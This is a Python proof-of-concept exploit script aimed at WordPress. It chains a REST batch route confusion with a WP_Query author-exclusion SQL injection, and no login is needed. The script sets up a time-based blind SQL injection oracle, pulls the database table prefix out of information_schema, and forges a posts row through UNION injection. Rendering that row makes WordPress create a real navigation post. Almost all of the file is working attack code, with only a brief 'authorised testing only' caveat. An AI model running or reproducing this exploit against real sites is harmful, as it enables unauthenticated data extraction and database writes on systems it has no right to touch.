#!/usr/bin/env python3
"""
PoC: WordPress render-time write primitive #3 -- Navigation fallback post.

Chain front door (unauthenticated):
  CVE-2026-63030  REST /batch/v1 route confusion  ->  a GET runs under posts::get_items()
  CVE-2026-60137  WP_Query author__not_in SQLi     ->  "UNION ALL SELECT <fake row>" forgery

We forge a `wp_posts` row whose post_content is a core navigation block with no ref:
    <!-- wp:navigation /-->
When WordPress renders that fake post during an unauthenticated `GET /wp/v2/posts`,
render_block_core_navigation() (wp-includes/blocks/navigation.php) finds no menu and calls
the fallback path -> WP_Navigation_Fallback::create_default_fallback()
(wp-includes/class-wp-navigation-fallback.php:275), which wp_insert_post()s a REAL
`wp_navigation` post:

    post_type = 'wp_navigation', post_status = 'publish', post_name = 'navigation'

This is the only OTHER unauthenticated "render creates a real post row" primitive besides
oEmbed. Caveats vs oEmbed: it is SINGLE-SHOT (skips if any published wp_navigation already
exists) and the slug is the FIXED string 'navigation' -- so it can back at most one forged
object, not the N attacker-named rows oEmbed provides.

    ./navigation_fallback_poc.py http://127.0.0.1:8182

Authorised testing only.
"""
import argparse, hashlib, json, secrets, statistics, sys, time
import urllib.parse, urllib.request

PRIMER = "http://:"                     # wp_parse_url() rejects it -> triggers the desync
SIZE_ATTRS = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'


def _q(p): return urllib.parse.urlencode(p)


class Oracle:
    """Batch-confusion transport + adaptive blind-boolean SQLi oracle."""
    def __init__(self, root, timeout=30.0):
        self.root = root.rstrip("/")
        self.ep = f"{self.root}/index.php?rest_route=/batch/v1"
        self.to, self.d, self.cut, self.mar = timeout, 0.35, None, None

    def fire(self, steps, wait=None):
        env = {"requests": [
            {"method": "POST", "path": PRIMER},
            {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": steps}},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
        req = urllib.request.Request(self.ep, data=json.dumps(env).encode(),
            method="POST", headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=wait or self.to) as r:
            return r.read()

    def timed(self, cond):
        pl = f"SELECT CASE WHEN ({cond}) THEN SLEEP({self.d}) ELSE 0 END"
        t0 = time.perf_counter()
        self.fire([{"method": "GET", "path": PRIMER},
            {"method": "GET", "path": "/wp/v2/widgets?" + _q({"author_exclude": pl})},
            {"method": "GET", "path": "/wp/v2/posts"}], wait=12)
        return time.perf_counter() - t0

    def arm(self):
        for _ in range(4):
            base = [self.timed("2=3") for _ in range(5)]
            hot = [self.timed("2=2") for _ in range(3)]
            b, h = statistics.median(base), statistics.median(hot)
            noise = statistics.median(abs(x - b) for x in base)
            if h - b > max(0.06, noise * 8):
                self.cut, self.mar = (b + h) / 2, max(0.02, noise * 3)
                return b, h
            self.d *= 2
        return None

    def ask(self, cond):
        dt = self.timed(cond)
        if abs(dt - self.cut) > self.mar:
            return dt > self.cut
        return statistics.median([dt, self.timed(cond), self.timed(cond)]) > self.cut

    def largest(self, tpl, lo, hi):
        while lo < hi:
            m = (lo + hi + 1) >> 1
            lo, hi = (m, hi) if self.ask(tpl.format(m)) else (lo, m - 1)
        return lo

    def number(self, sql):
        s, span = f"COALESCE(({sql}),0)", 1
        while self.ask(f"{s}>={span}"):
            span <<= 1
        return self.largest(f"{s}>={{0}}", span >> 1, span)

    def text(self, sql, cap=64):
        s = f"COALESCE(({sql}),0x00)"
        n = self.largest(f"CHAR_LENGTH({s})>={{0}}", 0, cap)
        return "".join(chr(self.largest(
            f"ASCII(SUBSTRING({s},{i},1))>={{0}}", 32, 126)) for i in range(1, n + 1))


def blob(s): return f"0x{s.encode().hex()}" if s else "''"

_COLS = ("ID", "post_author", "post_date", "post_date_gmt", "post_content", "post_title",
    "post_excerpt", "post_status", "comment_status", "ping_status", "post_password",
    "post_name", "to_ping", "pinged", "post_modified", "post_modified_gmt",
    "post_content_filtered", "post_parent", "guid", "menu_order", "post_type",
    "post_mime_type", "comment_count")
_EPOCH = "2020-01-01 00:00:00"


def forge(**c):
    """One wp_posts row rendered as SQL literals for UNION injection."""
    d = dict(ID=0, post_author=1, post_date=_EPOCH, post_date_gmt=_EPOCH, post_content="",
        post_title="", post_excerpt="", post_status="publish", comment_status="closed",
        ping_status="closed", post_password="", post_name="", to_ping="", pinged="",
        post_modified=_EPOCH, post_modified_gmt=_EPOCH, post_content_filtered="",
        post_parent=0, guid="", menu_order=0, post_type="post", post_mime_type="",
        comment_count=0)
    d.update(c)
    return ",".join(str(d[k]) if isinstance(d[k], int) else blob(d[k]) for k in _COLS)


def render_forged(o, content, slug):
    """Forge a post carrying `content` and force WP to render it (unauthenticated)."""
    inj = "3=4 UNION ALL SELECT " + forge(post_content=content, post_title=slug,
        post_name=slug) + " -- x"
    o.fire([{"method": "GET", "path": PRIMER},
        {"method": "GET", "path": "/wp/v2/widgets?" + _q({"author_exclude": f"0) AND {inj}",
            "per_page": -1, "orderby": "none", "context": "view"})},
        {"method": "GET", "path": "/wp/v2/posts"}], wait=60)


def find_prefix(o):
    tbl = o.text("SELECT TABLE_NAME FROM information_schema.TABLES "
        "WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME LIKE 0x255f706f737473 "
        "ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1")
    return tbl[:-5]


def main(argv=None):
    ap = argparse.ArgumentParser(description="PoC: navigation fallback post-row write primitive")
    ap.add_argument("url")
    ap.add_argument("--timeout", type=float, default=30.0)
    ns = ap.parse_args(argv)

    o = Oracle(ns.url, ns.timeout)
    print("[*] calibrating blind SQLi oracle ...")
    cal = o.arm()
    if not cal:
        print("[-] target not vulnerable"); return 1
    print(f"[+] injectable -- baseline {cal[0]:.3f}s vs delayed {cal[1]:.3f}s")

    prefix = find_prefix(o)
    print(f"[+] table prefix: {prefix!r}")

    before = o.number(f"SELECT COUNT(*) FROM `{prefix}posts` "
        f"WHERE post_type={blob('wp_navigation')}")
    print(f"[*] existing wp_navigation posts: {before}")

    tok = secrets.token_hex(5)
    print("[*] forging post with wp:navigation and rendering it unauth ...")
    render_forged(o, "<!-- wp:navigation /-->", f"nav_{tok}")

    print("[*] confirming wp_navigation post row (predicted post_name='navigation') ...")
    nid = o.number(f"SELECT ID FROM `{prefix}posts` WHERE post_type={blob('wp_navigation')} "
        f"AND post_status={blob('publish')} ORDER BY ID LIMIT 1")
    if nid > 0:
        slug = o.text(f"SELECT post_name FROM `{prefix}posts` WHERE ID={nid} LIMIT 1")
        state = "created now" if before == 0 else "pre-existing (single-shot primitive)"
        print(f"[+] WROTE  {prefix}posts.ID={nid}  post_type=wp_navigation  "
              f"post_name={slug!r}  [{state}]")
        return 0
    print("[-] MISS  no wp_navigation row found"); return 1


if __name__ == "__main__":
    sys.exit(main())
